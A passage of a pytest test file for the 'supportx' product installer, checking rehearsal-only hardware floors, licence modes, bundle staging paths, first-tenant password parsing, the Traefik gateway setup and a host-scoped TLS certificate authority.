            )  # fmt: skip
            assert "Traceback" not in done.stderr, done.stderr
    finally:
        for path in [folder.parent, folder, *folder.iterdir()]:
            path.chmod(path.stat().st_mode | stat.S_IWUSR)
    assert sorted(p.relative_to(tmp_path) for p in tmp_path.rglob("*")) == before


# --- the rehearsal-only switches (the coordinator's 5 guards) -------------------------------------

CI_RUNNER = {"cpus": lambda: 4, "memory": lambda: int(15.6 * 1024**3),
             "free_disk": lambda _p: 103 * 10**9}  # fmt: skip


@pytest.mark.parametrize(
    ("version", "refused"),
    [("0.0.0-rehearsal", False), ("1.0.0", True), ("0.0.0", True), ("0.0.0-rehearsal2", True)],
)
def test_the_ci_floor_is_for_the_rehearsal_bundle_only(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, version: str, refused: bool
) -> None:
    monkeypatch.setattr(ic, "load_bundle", lambda *_: bundle(tmp_path, {}, version))
    run = Fake({"systemctl": (3, ""), "helm": (1, "")})  # stops after the pre-flight
    answer = ic.init(init_args(preflight_floor="ci"), host(**CI_RUNNER), run)
    names = [s.name for s in answer.steps]
    if refused:
        assert answer.exit_code() == st.REFUSED
        assert "preflight floor" in names
        assert "cpu" not in names  # refused before anything ran
    else:
        steps = {s.name: s for s in answer.steps}
        # Measured and shown against the REAL minimums, passing down to CI's floor, then loud.
        assert steps["cpu"].ok
        assert "4 vCPU (at least 8) BELOW THE POC MINIMUM" in steps["cpu"].detail
        assert steps["disk"].ok
        assert "(at least 200)" in steps["disk"].detail
        assert steps["CI FLOOR"].detail == "!!! below POC minimums, rehearsal only !!!"


def test_without_the_flag_a_ci_runner_is_refused_even_for_the_rehearsal(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(ic, "load_bundle", lambda *_: bundle(tmp_path, {}, ic.REHEARSAL_VERSION))
    answer = ic.init(init_args(), host(**CI_RUNNER), Fake({"systemctl": (3, "")}))
    assert answer.exit_code() == st.REFUSED
    assert {s.name for s in answer.steps if not s.ok} == {"cpu", "memory", "disk"}


def test_the_ci_floor_never_relaxes_kernel_ports_or_clock(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.setattr(ic, "load_bundle", lambda *_: bundle(tmp_path, {}, ic.REHEARSAL_VERSION))
    bad = host(**CI_RUNNER, kernel=lambda: "5.4.0", port_free=lambda p: p != 80)
    run = Fake({"systemctl": (3, ""), "timedatectl": (0, "no\n")})
    answer = ic.init(init_args(preflight_floor="ci"), bad, run)
    assert answer.exit_code() == st.REFUSED
    assert {s.name for s in answer.steps if not s.ok} == {"kernel", "ports", "clock"}
    assert "CI FLOOR" not in {s.name for s in answer.steps}


@pytest.mark.parametrize(("version", "refused"), [("0.0.0-rehearsal", False), ("1.0.0", True)])
def test_subscription_mode_goes_through_the_same_gate(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, version: str, refused: bool
) -> None:
    found = bundle(
        tmp_path, {"charts/supportx-1.0.0.tgz": b"x", "charts/prereqs/index.json": b"[]"}, version
    )
    monkeypatch.setattr(ic, "load_bundle", lambda *_: found)
    state = tmp_path / "install.json"
    st.write_state({"host": "sx.bank.example", "bundle": str(found.root), "keys": ["k"],
                    "cosign": "cosign", "mode": "online", "backup": {}}, state)  # fmt: skip
    monkeypatch.setattr(st, "STATE", state)
    args = argparse.Namespace(values=None, licence_mode="subscription", json=False)
    answer = ic.up(args, host(), Fake({"helm": (1, "stop here")}))
    assert answer.refused is refused
    assert ("licence mode" in {s.name for s in answer.steps}) is True


def test_a_release_can_never_carry_the_rehearsal_version() -> None:
    import importlib.util  # noqa: PLC0415 - this test only

    path = Path(__file__).resolve().parents[2] / "release" / "release_inputs.py"
    spec = importlib.util.spec_from_file_location("release_inputs", path)
    assert spec is not None
    assert spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    with pytest.raises(SystemExit, match=r"x\.y\.z"):
        module.outputs(ic.REHEARSAL_VERSION, "")


def test_every_script_secrets_sh_runs_is_in_the_bundle_and_copied() -> None:
    """Trial 4: secrets.sh runs sign-in-key.sh beside itself; the bundle lacked it."""
    import re  # noqa: PLC0415 - this test only

    root = Path(__file__).resolve().parents[3]
    called = set(re.findall(r'\$\(dirname "\$0"\)/([\w.-]+\.sh)',
                            (root / "deploy/scripts/secrets.sh").read_text()))  # fmt: skip
    assert called == {"sign-in-key.sh"}
    assert set(ic.SECRET_SCRIPTS) == {"secrets.sh", *called}
    staging = (root / "deploy/release/stage_bundle.sh").read_text()  # release.yml calls it
    copy = next(line for line in staging.splitlines() if "deploy/scripts/secrets.sh" in line)
    for script in ic.SECRET_SCRIPTS:
        assert f"deploy/scripts/{script}" in copy, script


def test_secrets_copies_both_scripts_or_names_the_missing_one(tmp_path: Path) -> None:
    found = bundle(tmp_path, {"installer/secrets.sh": b"#!/bin/sh\n"})
    answer = st.Answer("init")
    assert not ic._secrets(answer, found, Fake(), tmp_path)
    assert "installer/sign-in-key.sh" in answer.steps[-1].detail
    found = bundle(tmp_path / "b", {"installer/secrets.sh": b"a", "installer/sign-in-key.sh": b"b"})
    work = tmp_path / "work"
    work.mkdir()
    assert ic._secrets(st.Answer("init"), found, Fake(), work)
    assert sorted(p.name for p in work.iterdir()) == ["secrets.sh", "sign-in-key.sh"]


# Each declared read, and the stage_bundle.sh line that puts it in the bundle.
SECRETS_COPY = 'cp deploy/scripts/secrets.sh deploy/scripts/sign-in-key.sh "$root/installer/"'
TRAEFIK_COPY = 'cp deploy/k3d/traefik-config.yaml "$root/installer/traefik-config.yaml"'
STAGED_BY = {
    "installer/traefik-config.yaml": TRAEFIK_COPY,
    "installer/secrets.sh": SECRETS_COPY,
    "installer/sign-in-key.sh": SECRETS_COPY,
    "charts/values-images.yaml": '> "$root/charts/values-images.yaml"',
    "charts/prereqs/index.json": '> "$root/charts/prereqs/index.json"',
    "charts/prereqs/*.tgz": 'cp "$prereqs"/*.tgz "$root/charts/prereqs/"',
    "charts/supportx-*.tgz": 'helm package deploy/helm/supportx --destination "$root/charts"',
    "k3s/install.sh": 'cp "$k3s/"* "$root/k3s/"',
    "k3s/k3s": 'cp "$k3s/"* "$root/k3s/"',
    "k3s/k3s-*": 'cp "$k3s/"* "$root/k3s/"',
    "k3s/k3s-airgap-images-*.tar.zst": 'cp "$k3s/"* "$root/k3s/"',
    "images/oci/*": 'oras cp --recursive --to-oci-layout "$ref" "$root/images/oci:$name"',
    "images/third-party/oci/*": "third_party_layout.py stage",
}  # fmt: skip


def test_the_installer_reads_only_declared_bundle_paths() -> None:
    """Every literal bundle path in the installer's code matches a BUNDLE_READS entry."""
    import fnmatch  # noqa: PLC0415 - this test only
    import re  # noqa: PLC0415 - this test only

    here = Path(__file__).resolve().parents[1]
    found = set()
    for source in ("install_cluster.py", "install_licence.py"):
        text = (here / source).read_text()
        found |= set(re.findall(r'f?"((?:installer|charts|k3s|images)/[^"]*)"', text))
    found -= set(ic.BUNDLE_READS)  # the declaration itself
    # Host paths (under /var/lib/rancher), not in the bundle.
    found -= {"k3s/agent/images", "k3s/server/manifests"}
    for raw in found:
        pattern = re.sub(r"\{[^}]*\}", "*", raw)  # an f-string's fields: any value
        assert any(
            fnmatch.fnmatch(glob, pattern)
            or fnmatch.fnmatch(pattern, glob)
            or glob.startswith(pattern + "/")  # a folder the code walks (images/oci)
            for glob in ic.BUNDLE_READS
        ), raw


def test_stage_bundle_sh_stages_every_declared_read() -> None:
    """The one staging script (release.yml and the rehearsal) puts each declared path there."""
    script = (Path(__file__).resolve().parents[2] / "release" / "stage_bundle.sh").read_text()
    assert set(STAGED_BY) == set(ic.BUNDLE_READS)
    for path, line in STAGED_BY.items():
        assert line in script, path


def test_a_failure_without_an_answer_shows_the_commands_own_last_line() -> None:
    """Trial 9: the operator saw only kubectl's "command terminated with exit code 1"."""
    out = ("2026-12-11 [error] first_tenant_failed error=ConnectionRefusedError\n"
           "one_time_password would never be here, but if it were: skipped\n"
           "command terminated with exit code 1\n")  # fmt: skip
    assert il.why(out) == (
        "2026-12-11 [error] first_tenant_failed error=ConnectionRefusedError (exit 1)"
    )
    assert (
        il.why("Traceback ...\nModuleNotFoundError: No module named 'workers.first_tenant'\n")
        == "ModuleNotFoundError: No module named 'workers.first_tenant'"
    )
    assert il.why("command terminated with exit code 137\n") == "(no output) (exit 137)"


def test_a_licence_refusal_says_what_to_do() -> None:
    refusal = json.dumps({"answer": il.FIRST_TENANT_ANSWER, "error": "licence_not_active"})
    run = Fake({"get deploy supportx-indexes": (0, json.dumps(INDEXES)),
                "exec -i supportx-first-tenant": (1, refusal)})  # fmt: skip
    answer = il.first_tenant(tenant_args(), run)
    assert answer.steps[-1].detail == (
        "refused: licence_not_active: import the licence first: "
        "supportx-install import-licence <file>"
    )


def test_the_rehearsal_plan_is_asked_only_after_ups_gate(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    state = tmp_path / "install.json"
    monkeypatch.setattr(st, "STATE", state)
    run = tenant_run({"tenant": "created", "admin": "created"})
    il.first_tenant(tenant_args(), run)
    assert "--rehearsal-plan" not in _exec(run)  # no state: never
    st.write_state({"licence_mode": "licence_file"}, state)
    run = tenant_run({"tenant": "created", "admin": "created"})
    il.first_tenant(tenant_args(), run)
    assert "--rehearsal-plan" not in _exec(run)
    st.write_state({"licence_mode": "subscription"}, state)  # written by up after its gate
    run = tenant_run({"tenant": "created", "admin": "created"})
    answer = il.first_tenant(tenant_args(), run)
    assert "--rehearsal-plan" in _exec(run)
    # Shown as a step (trial 11 could not tell whether it was asked).
    assert any(s.name == "rehearsal plan" and "requested" in s.detail for s in answer.steps)


def test_first_tenant_needs_root_to_read_the_install_state(monkeypatch: pytest.MonkeyPatch) -> None:
    """Trial 11: without root the recorded mode was unreadable, so no rehearsal plan was asked."""
    monkeypatch.setattr(il, "_is_root", lambda: False)
    run = Fake()
    answer = il.first_tenant(tenant_args(), run)
    assert answer.refused
    assert answer.steps[-1].name == "root"
    assert run.commands == []


# --- the first-tenant answer contract (trial 14: a log line was taken for the answer) ------------

PRODUCTION_LOGS = "\n".join(json.dumps(line) for line in (
    {"event": "licence_release_date_unknown", "level": "warning", "timestamp": "t"},
    {"event": "first_admin_done", "level": "info", "timestamp": "t", "tenant_id": "x",
     "user_id": "y", "organization": "created", "admin": "created"},
))  # fmt: skip


def test_the_password_survives_json_logs_on_the_same_stream() -> None:
    """kubectl exec gives the answer (stdout) then the logs (stderr, JSON in production)."""
    answer = {"answer": il.FIRST_TENANT_ANSWER, "tenant": "created", "admin": "created",
              "organization": "created", "tenant_id": "x",
              "one_time_password": "Xy7-once"}  # fmt: skip
    out = json.dumps(answer) + "\n" + PRODUCTION_LOGS + "\n"
    found = il._answer_line(out, il.FIRST_TENANT_ANSWER)
    assert found is not None
    assert found["one_time_password"] == "Xy7-once"
    # The bug: unmarked, the last JSON line was the first_admin_done log, with no password.
    assert il._answer_line(PRODUCTION_LOGS + "\n", il.FIRST_TENANT_ANSWER) is None
    assert il._answer_line(PRODUCTION_LOGS + "\n") is None  # never a log line, any command


def test_first_tenant_shows_the_password_with_production_logs_after_the_answer() -> None:
    answer = {"answer": il.FIRST_TENANT_ANSWER, "tenant": "created", "admin": "created",
              "one_time_password": "Xy7-once"}  # fmt: skip
    stream = json.dumps(answer) + "\n" + PRODUCTION_LOGS
    run = Fake({"get deploy supportx-indexes": (0, json.dumps(INDEXES)),
                "exec -i supportx-first-tenant": (0, stream)})  # fmt: skip
    result = il.first_tenant(tenant_args(), run)
    assert result.secret == "Xy7-once"
    assert [s.detail for s in result.steps if s.name == "tenant"] == ["bank: created"]


def test_the_marker_is_the_workers_own() -> None:
    """One constant on each side, held together here (the backend's, once #908 is in)."""
    worker = Path(__file__).resolve().parents[3] / "backend" / "workers" / "first_tenant.py"
    if not worker.exists() or "ANSWER_KIND" not in worker.read_text():
        pytest.skip("the first-tenant worker (#908) is not in this tree yet")
    found = re.search(r'^ANSWER_KIND = "([^"]+)"$', worker.read_text(), re.MULTILINE)
    assert found is not None
    assert found[1] == il.FIRST_TENANT_ANSWER


def test_up_waits_for_the_licence_workers_first_check_bounded() -> None:
    """Rehearsal 12-12: a licence imported before it came out read-only (clock_missing)."""
    answer = st.Answer("up")
    later = iter(["", "", "bGFzdHNlZW4="])  # the seal's field appears on the third look

    def run(command: Sequence[str], *, stdin: bytes | None = None) -> tuple[int, str]:
        del stdin
        if "secret" in command:
            assert "jsonpath={.data.last_seen}" in command  # its presence only
            return 0, next(later)
        return 0, ""

    assert ic._first_licence_check(answer, run)
    assert answer.steps[-1].detail == (
        "checked the installation: a licence can be imported (an imported licence is kept)"
    )
    answer = st.Answer("up")
    assert not ic._first_licence_check(answer, Fake({"get secret": (0, "")}))
    assert "support-bundle" in answer.steps[-1].detail


def test_an_early_import_refusal_points_at_the_licence_worker(tmp_path: Path) -> None:
    licence = tmp_path / "licence.json"
    licence.write_bytes(b"{}")
    run = Fake({"exec": (1, '{"error": "activation_not_checked_yet"}\n')})
    answer = il.import_licence(argparse.Namespace(file=str(licence)), run)
    assert "licence worker has not checked" in answer.steps[-1].detail
    assert "support-bundle" in answer.steps[-1].detail


# --- the gateway (trial 18: every route a bare 404; k3s's Traefik lacked the Gateway API) ---------


def test_init_turns_traefiks_gateway_api_on_and_never_overwrites(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    config = b"kind: HelmChartConfig\n# kubernetesGateway enabled\n"
    found = bundle(tmp_path, {"installer/traefik-config.yaml": config})
    monkeypatch.setattr(ic, "K3S_MANIFESTS", tmp_path / "manifests")
    answer = st.Answer("init")
    assert ic._traefik_config(answer, found)
    assert (tmp_path / "manifests" / "traefik-config.yaml").read_bytes() == config
    assert ic._traefik_config(st.Answer("init"), found)  # a re-run: the same file, fine
    (tmp_path / "manifests" / "traefik-config.yaml").write_bytes(b"the operator's own\n")
    answer = st.Answer("init")
    assert not ic._traefik_config(answer, found)
    assert "merge" in answer.steps[-1].detail
    assert (tmp_path / "manifests" / "traefik-config.yaml").read_bytes() == b"the operator's own\n"


def test_the_traefik_config_goes_in_before_k3s_starts() -> None:
    source = (Path(__file__).resolve().parents[1] / "install_cluster.py").read_text()
    chain = source[source.index("_install_helm(answer, arch, run, work)") :]
    assert chain.index("_traefik_config(") < chain.index("_install_k3s(")


@pytest.mark.parametrize(
    ("health", "me", "ok"),
    [
        ("200 application/json", "401 application/problem+json", True),
        ("200 application/json", "200 application/json", True),
        ("404 text/plain; charset=utf-8", "404 text/plain; charset=utf-8", False),  # trial 18
        ("200 application/json", "404 text/plain; charset=utf-8", False),
        ("200 application/json", "404 application/json", False),
    ],
)
def test_up_fails_naming_the_route_when_the_api_is_not_reached(
    health: str, me: str, ok: bool
) -> None:
    run = Fake({"/api/v1/health": (0, health), "/api/v1/auth/me": (0, me)})
    answer = st.Answer("up")
    assert ic._routes(answer, run, "sx.bank.example", 443) is ok
    if not ok:
        assert "https://sx.bank.example/api/v1/" in answer.steps[-1].detail
    probe = next(c for c in run.commands if c[0] == "curl")
    assert "sx.bank.example:443:127.0.0.1" in probe  # from this server, whatever DNS says


def test_third_party_images_come_from_the_bundle_online_too(tmp_path: Path) -> None:
    """Trial 18: Docker Hub needed three tries. Both sets are imported, hashed, on any mode."""
    third = {
        "images/third-party/oci/index.json": json.dumps(
            {"schemaVersion": 2, "manifests": []}
        ).encode(),
        "images/third-party/oci/oci-layout": b'{"imageLayoutVersion": "1.0.0"}',
    }
    found = bundle(tmp_path, {**our_layout(), **third})
    run = Fake()
    answer = st.Answer("init")
    assert ic._import_images(answer, found, "amd64", run, tmp_path)
    imports = [c for c in run.commands if c[:2] == ["k3s", "ctr"]]
    assert len(imports) == 2
    assert "--platform" not in imports[0]  # ours: one platform already
    assert imports[1][imports[1].index("--platform") + 1] == "linux/amd64"
    assert [s.name for s in answer.steps] == ["our images", "third-party images"]


def test_the_poc_ca_vouches_for_the_host_only_and_its_key_is_gone(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """Lane A's pre-review: a 10-year, unconstrained CA key left on disk. Proved with OpenSSL
    that a certificate for any other name fails against this CA."""
    monkeypatch.setattr(ic, "SUPPORTX_DIR", tmp_path)

    def run(command: Sequence[str], *, stdin: bytes | None = None) -> tuple[int, str]:
        del stdin
        if command[:2] == ["openssl", "req"] and "-keyout" in command:
            Path(command[command.index("-keyout") + 1]).write_text("key")
        return (1, "NotFound") if "get" in command else (0, "")

    answer = st.Answer("init")
    ic._tls(answer, init_args(host="sx.bank.example"), run)
    assert answer.steps[-1].ok, answer.steps
    assert not (tmp_path / "tls" / "ca.key").exists()  # signs nothing ever again
    assert (tmp_path / "tls" / "server.key").exists()


@pytest.mark.parametrize(
    "code",
    ["admin_email_in_use", "admin_not_a_technician", "admin_inactive", "tenant_has_an_admin"],
)
def test_first_tenants_refusals_say_what_to_do(code: str) -> None:
    """#908's refusals (no takeover, no requester, no second admin) each name the next step."""
    refusal = json.dumps({"answer": il.FIRST_TENANT_ANSWER, "error": code})
    run = Fake({"get deploy supportx-indexes": (0, json.dumps(INDEXES)),
                "exec -i supportx-first-tenant": (1, refusal)})  # fmt: skip
    detail = il.first_tenant(tenant_args(), run).steps[-1].detail
    assert detail.startswith(f"refused: {code}: ")
    assert len(detail) > len(f"refused: {code}: ") + 20
